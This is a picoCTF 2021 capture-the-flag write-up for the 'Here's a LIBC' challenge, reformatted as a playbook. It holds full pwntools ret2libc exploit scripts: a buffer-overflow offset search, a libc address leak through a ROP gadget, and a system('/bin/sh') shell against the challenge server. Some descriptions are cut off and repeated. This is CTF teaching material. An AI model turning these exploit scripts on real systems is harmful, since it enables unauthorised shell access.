# Here's a LIBC

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-22EE5FF50A57C972`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2021/Binary_Exploitation/Heres_a_LIBC.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** picoCTF
**Difficulty:** hard

## Description

Challenge link: https://learn.cylabacademy.org/library/179

## Concept

Challenge link: https://learn.cylabacademy.org/library/179

## Objective

Reproduce the documented solution for Here's a LIBC and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Analyse what was given
- Analyse what was given (command 2)
- Do a test run of the binary

## Tools

netcat, python, pwntools, checksec, strings, file, ghidra

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/179

**Expected:** Level: Hard
Points: 90
Tags: picoCTF 2021, Binary Exploitation
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: MADSTACKS

Description:
I am once again asking for you to pwn this binary vuln libc.so.6 Makefile 

nc mercury.picoctf.net 24159

Hints:
1. PWNTools has a lot of useful features for getting offsets.

### analysis: Analyse what was given

Contents of the Makefile And general info on the binary file The NX-bit is set which means no execution of code from the stack.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC]
└─$ cat Makefile
all:
        gcc -Xlinker -rpath=./ -m64 -fno-stack-protector -no-pie -o vuln vuln.c

clean:
        rm vuln
```

### analysis: Analyse what was given (command 2)

Contents of the Makefile And general info on the binary file The NX-bit is set which means no execution of code from the stack.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC]
└─$ file vuln
vuln: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=e5dba3e6ed29e457cd104accb279e127285eecd0, not stripped

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC]
└─$ checksec --file=vuln
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   RW-RUNPATH   68 Symbols        No    0               0               vuln
```

### analysis: Do a test run of the binary

Let's try to run the binary Ah, that failed because of libc version inconsistencies Provided Libc version is 2.27 instead of current 2.36. The tool pwninit can fix this for us Now we have a patched binary that we can run

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC]
└─$ ./vuln
Inconsistency detected by ld.so: dl-call-libc-early-init.c: 37: _dl_call_libc_early_init: Assertion `sym != NULL' failed!
```

### analysis: Do a test run of the binary (command 2)

Let's try to run the binary Ah, that failed because of libc version inconsistencies Provided Libc version is 2.27 instead of current 2.36. The tool pwninit can fix this for us Now we have a patched binary that we can run

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC]
└─$ strings libc.so.6 | grep version
versionsort64
versionsort
argp_program_version_hook
gnu_get_libc_version
argp_program_version
RPC: Incompatible versions of RPC
RPC: Program/version mismatch

Print program version
(PROGRAM ERROR) No version known!?
%s: %s; low version = %lu, high version = %lu
GNU C Library (Ubuntu GLIBC 2.27-3ubuntu1.2) stable release version 2.27.
Compiled by GNU CC version 7.5.0.
.gnu.version
.gnu.version_d
.gnu.version_r

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC]
└─$ ldd --version
ldd (Debian GLIBC 2.36-4) 2.36
Copyright (C) 2022 Free Software Foundation, Inc.
This is free software; see the source for copying conditions.  There is NO
warranty; not even for MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.
Written by Roland McGrath and Ulrich Drepper.
```

### analysis: Do a test run of the binary (command 3)

Let's try to run the binary Ah, that failed because of libc version inconsistencies Provided Libc version is 2.27 instead of current 2.36. The tool pwninit can fix this for us Now we have a patched binary that we can run

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC]
└─$ ~/.cargo/bin/pwninit
bin: ./vuln
libc: ./libc.so.6
ld: ./ld-2.27.so

unstripping libc
https://launchpad.net/ubuntu/+archive/primary/+files//libc6-dbg_2.27-3ubuntu1.2_amd64.deb
warning: failed unstripping libc: failed running eu-unstrip, please install elfutils: No such file or directory (os error 2)
copying ./vuln to ./vuln_patched
running patchelf on ./vuln_patched
writing solve.py stub
```

### analysis: Decompile in Ghidra

Next, let's decompile the file in Ghidra and study the code. Import the file in Ghidra and analyze it with the default settings. Double-click on the main function to show the decompiled version of it. The main logic seems to be in the do_stuff function The function uses scanf to read an unlimited amount of characters into the local_88 buffer of length 112. This allows us to overflow the buffer and perform a ROP attack. Ultimately we want to execute system(/bin/sh) to get a shell. But this will b

```c
void main(undefined4 param_1,undefined8 param_2)

{
  char cVar1;
  char acStack168 [24];
  undefined8 uStack144;
  undefined8 local_88;
  undefined4 local_7c;
  undefined8 local_78;
  undefined8 local_70;
  undefined8 local_68;
  undefined2 local_60;
  undefined local_5e;
  char *local_50;
  undefined8 local_48;
  ulong local_40;
  __gid_t local_34;
  ulong local_30;
  
  uStack144 = 0x40079c;
  local_88 = param_2;
  local_7c = param_1;
  setbuf(stdout,(char *)0x0);
  uStack144 = 0x4007a1;
  local_34 = getegid();
  uStack144 = 0x4007bb;
  setresgid(local_34,local_34,local_34);
  local_40 = 0x1b;
  local_78 = 0x20656d6f636c6557;
  local_70 = 0x636520796d206f74;
  local_68 = 0x6576726573206f68;
  local_60 = 0x2172;
  local_5e = 0;
  local_48 = 0x1a;
  local_50 = acStack168;
  for (local_30 = 0; local_30 < local_40; local_30 = local_30 + 1) {
    cVar1 = convert_case((int)*(char *)((long)&local_78 + local_30),local_30);
    local_50[local_30] = cVar1;
  }
  puts(local_50);
  do {
    do_stuff();
  } while( true );
}
```

**Expected:** show the decompiled version of it.

### analysis: Decompile in Ghidra (command 2)

Next, let's decompile the file in Ghidra and study the code. Import the file in Ghidra and analyze it with the default settings. Double-click on the main function to show the decompiled version of it. The main logic seems to be in the do_stuff function The function uses scanf to read an unlimited amount of characters into the local_88 buffer of length 112. This allows us to overflow the buffer and perform a ROP attack. Ultimately we want to execute system(/bin/sh) to get a shell. But this will b

```c
void do_stuff(void)

{
  char cVar1;
  undefined local_89;
  char local_88 [112];
  undefined8 local_18;
  ulong local_10;
  
  local_18 = 0;
  __isoc99_scanf("%[^\n]",local_88);
  __isoc99_scanf(&DAT_0040093a,&local_89);
  for (local_10 = 0; local_10 < 100; local_10 = local_10 + 1) {
    cVar1 = convert_case((int)local_88[local_10],local_10);
    local_88[local_10] = cVar1;
  }
  puts(local_88);
  return;
}
```

**Expected:** show the decompiled version of it.

### analysis: Stage 0 - Identify the offset to the return address

The first step in our exploitation is to find the offset to the return address of the do_stuff function. If we send a specific sequence of characters that is a de Bruijn sequence we can easily calculate the offset to the return address. We will use pwntools with the cyclic function that generates a de Bruijn sequence and then the cyclic_find function will calculate the offset for us. Running the script to get the offset We can see that the offset is 136.

```python
#!/usr/bin/env python3

from pwn import *

exe = context.binary = ELF("./vuln_patched", checksec=False)

# Set output level (critical, error, warning, info (default), debug)
context.log_level = "info"

PROMPT = b'WeLcOmE To mY EcHo sErVeR!\n'

def find_offset(payload):
    # Launch process
    p = process([exe.path])
    # Send the payload
    p.sendlineafter(PROMPT, payload)
    # Wait for the process to crash
    p.wait()
    # Read pattern from the coredump file and then print it
    pattern = p.corefile.read(p.corefile.sp, 4).decode()
    log.info(f"4-byte pattern is: {pattern}")
    # Calculate the offset and then print it
    offset = cyclic_find(pattern)  
    log.info(f"Offset is: {offset}")
    # Cleanup core files
    os.system("rm core.* > /dev/null")
    return offset

offset = find_offset(cyclic(200))
```

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC]
└─$ ~/python_venvs/pwntools/bin/python find_offset.py
[+] Starting local process '/mnt/hgfs/CTFs/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC/vuln_patched': pid 30888
[*] Process '/mnt/hgfs/CTFs/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC/vuln_patched' stopped with exit code -11 (SIGSEGV) (pid 30888)
[+] Parsing corefile...: Done
[*] '/mnt/hgfs/CTFs/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC/core.30888'
    Arch:      amd64-64-little
    RIP:       0x400770
    RSP:       0x7ffdc029aa78
    Exe:       '/mnt/hgfs/CTFs/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC/vuln_patched' (0x400000)
    Fault:     0x6261616b6261616a
[*] 4-byte pattern is: jaab
[*] Offset is: 136

### analysis: Stage 1  - Calculate Libc base address

Next, we need to calculate the Libc base address with the help of a leaked address of the puts function. In Linux, the first function argument is passed in the RDI-register according to the calling conventions. Therefore, we need to find a pop rdi-gadget. We can use Ropper for this The gadget is at address 0x400913. We expand our previous python script with a new function find_libc_base Run the sctipt to get the Libc base address We can see that the address of Libc (for this execution) was 0x7f2

```python
#!/usr/bin/env python3

from pwn import *

exe = context.binary = ELF("./vuln_patched", checksec=False)
libc = ELF("./libc.so.6", checksec=False)

# Set output level (critical, error, warning, info (default), debug)
context.log_level = "info"

PROMPT = b'WeLcOmE To mY EcHo sErVeR!\n'

def find_offset(payload):
    # Launch process
    p = process([exe.path])
    # Send the payload
    p.sendlineafter(PROMPT, payload)
    # Wait for the process to crash
    p.wait()
    # Read pattern from the coredump file and then print it
    pattern = p.corefile.read(p.corefile.sp, 4).decode()
    log.info(f"4-byte pattern is: {pattern}")
    # Calculate the offset and then print it
    offset = cyclic_find(pattern)  
    log.info(f"Offset is: {offset}")
    # Cleanup core files
    os.system("rm core.* > /dev/null")
    return offset

def find_libc_base():
    # From ropper
    pop_rdi = 0x400913

    # Build the payload
    payload = flat({
        offset: [
            pop_rdi,
            exe.got.puts,
            exe.plt.puts,
            exe.symbols.do_stuff
        ]
    })

    io.sendlineafter(PROMPT, payload)
    io.recvline()

    # Retrieve GOT puts address
    got_puts = unpack(io.recv()[:6].ljust(8, b'\x00'))
    log.info("Leaked GOT puts address: %#x", got_puts)

    # Subtract puts offset to get libc base
    libc_base = got_puts - libc.symbols.puts
    log.info("Libc base address: %#x", libc_base)
    return libc_base
    

offset = find_offset(cyclic(200))

io = process([exe.path])

# Stage 1 - Leak puts address to calculate Libc base
libc.address = find_libc_base()

io.close()
```

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC]
└─$ ~/python_venvs/ropper/bin/ropper -f vuln --search "pop rdi"
[INFO] Load gadgets for section: LOAD
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop rdi

[INFO] File: vuln
0x0000000000400913: pop rdi; ret;
...
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC]
└─$ ~/python_venvs/pwntools/bin/python leak_libc_addr.py 
[+] Starting local process '/mnt/hgfs/CTFs/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC/vuln_patched': pid 79734
[*] Process '/mnt/hgfs/CTFs/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC/vuln_patched' stopped with exit code -11 (SIGSEGV) (pid 79734)
[+] Parsing corefile...: Done
[*] '/mnt/hgfs/CTFs/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC/core.79734'
    Arch:      amd64-64-little
    RIP:       0x400770
    RSP:       0x7fffa12416e8
    Exe:       '/mnt/hgfs/CTFs/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC/vuln_patched' (0x400000)
    Fault:     0x6261616b6261616a
[*] 4-byte pattern is: jaab
[*] Offset is: 136
[+] Starting local process '/mnt/hgfs/CTFs/picoCTF/picoCTF_2021/Bina

### exploitation: Stage 2 - Exploit with system(/bin/sh)

We expand our script even further with a call to system(/bin/sh) to get a shell Now it's time to try the exploit on the remote system And there we have the flag. For additional information, please see the references below.

```python
#!/usr/bin/env python3

from pwn import *

exe = context.binary = ELF("./vuln_patched", checksec=False)
libc = ELF("./libc.so.6", checksec=False)

# Set output level (critical, error, warning, info (default), debug)
context.log_level = "info"

PROMPT = b'WeLcOmE To mY EcHo sErVeR!\n'

# Gadget(s) retrieved from ropper
pop_rdi = 0x400913

def find_offset(payload):
    # Launch process
    p = process([exe.path])
    # Send the payload
    p.sendlineafter(PROMPT, payload)
    # Wait for the process to crash
    p.wait()
    # Read pattern from the coredump file and then print it
    pattern = p.corefile.read(p.corefile.sp, 4).decode()
    log.info(f"4-byte pattern is: {pattern}")
    # Calculate the offset and then print it
    offset = cyclic_find(pattern)  
    log.info(f"Offset is: {offset}")
    # Cleanup core files
    os.system("rm core.* > /dev/null")
    return offset

def find_libc_base():
    # Build the payload
    payload = flat({
        offset: [
            pop_rdi,
            exe.got.puts,
            exe.plt.puts,
            exe.symbols.do_stuff
        ]
    })

    io.sendlineafter(PROMPT, payload)
    io.recvline()

    # Retrieve GOT puts address
    got_puts = unpack(io.recv()[:6].ljust(8, b'\x00'))
    log.info("Leaked GOT puts address: %#x", got_puts)

    # Subtract puts offset to get libc base
    libc_base = got_puts - libc.symbols.puts
    log.info("Libc base address: %#x", libc_base)
    return libc_base

def get_shell():
    # Prepare for system(/bin/sh) call
    log.info("System address: %#x", libc.symbols.system)
    bin_sh = next(libc.search(b'/bin/sh\x00'))
    log.info("/bin/sh address: %#x", bin_sh)

    # Payload to get shell
    payload = flat({
        offset: [
            pop_rdi,        # Dummy call (stack alignment)
            exe.got.puts,   # Dummy call (stack alignment)
            exe.plt.puts,   # Dummy call (stack alignment)
            pop_rdi,
            bin_sh,
            libc.symbols.system
        ]
    })

    io.sendline(payload)
    io.recvline()
    io.recvline()

offset = find_offset(cyclic(200))

io = remote('mercury.picoctf.net', 24159)

# Stage 1 - Leak puts address to calculate Libc base
libc.address = find_libc_base()

# Stage 2 - Exploit with system(/bin/sh)
get_shell()

io.interactive()
```

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC]
└─$ ~/python_venvs/pwntools/bin/python exploit.py
[+] Starting local process '/mnt/hgfs/CTFs/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC/vuln_patched': pid 83467
[*] Process '/mnt/hgfs/CTFs/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC/vuln_patched' stopped with exit code -11 (SIGSEGV) (pid 83467)
[+] Parsing corefile...: Done
[*] '/mnt/hgfs/CTFs/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC/core.83467'
    Arch:      amd64-64-little
    RIP:       0x400770
    RSP:       0x7ffcdd40e398
    Exe:       '/mnt/hgfs/CTFs/picoCTF/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC/vuln_patched' (0x400000)
    Fault:     0x6261616b6261616a
[*] 4-byte pattern is: jaab
[*] Offset is: 136
[+] Opening connection to mercury.picoctf.net on port 24159: Done
[*] Leaked GOT puts address: 0x7f47314dea30
[*] Libc base address: 0x7f473145e000
[*] System address: 0x7f47314ad4e0
[*] /bin/sh address: 0x7f47316

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2021/Binary_Exploitation/Heres_a_LIBC.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2021/Binary_Exploitation/Heres_a_LIBC.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
